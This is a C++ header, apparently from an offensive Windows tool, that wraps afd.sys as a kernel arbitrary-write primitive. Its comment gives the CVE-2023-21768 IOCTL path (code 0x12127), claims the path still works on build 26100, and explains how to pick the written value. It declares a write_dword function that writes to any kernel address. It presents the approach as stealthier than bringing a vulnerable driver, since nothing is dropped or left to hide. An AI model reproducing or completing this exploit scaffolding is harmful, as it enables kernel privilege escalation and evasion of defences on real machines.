#pragma once
#include <cstdint>

/* afd.sys (AFD for WinSock) as the write primitive.
 *
 * afd.sys is Microsoft-signed and already loaded on every machine, so unlike a
 * BYOVD helper it costs nothing at all: no image dropped, no service created,
 * no module added to PsLoadedModuleList, nothing to unload or hide.
 *
 * The used path is the CVE-2023-21768 shape that is still present in 26100:
 *
 *   DeviceIoControl(socket, IOCTL_AFD_NOTIFY_SOCK (0x12127), &packet, 0x30,
 *                   NULL, 0)
 *     -> AfdNotifySock
 *     -> AfdNotifyRemoveIoCompletion
 *     -> IoRemoveIoCompletion(completion port) -> count
 *     -> *(DWORD*)packet.control_data = count
 *
 * The written value is the number of completion packets the port handed back,
 * so the value is ours to choose: post N packets with length_out == N.  One
 * constraint comes from the code itself - Count <= 1 always removes at least
 * one packet, so the smallest value the primitive can write is 1. */
namespace afd
{
	bool open( );
	void close( );

	/* Write four bytes at a kernel virtual address.  value 0 becomes 1. */
	bool write_dword( uint64_t address, uint32_t value );

	/* What the write primitive can actually express. */
	constexpr uint32_t minimum_value = 1;
}
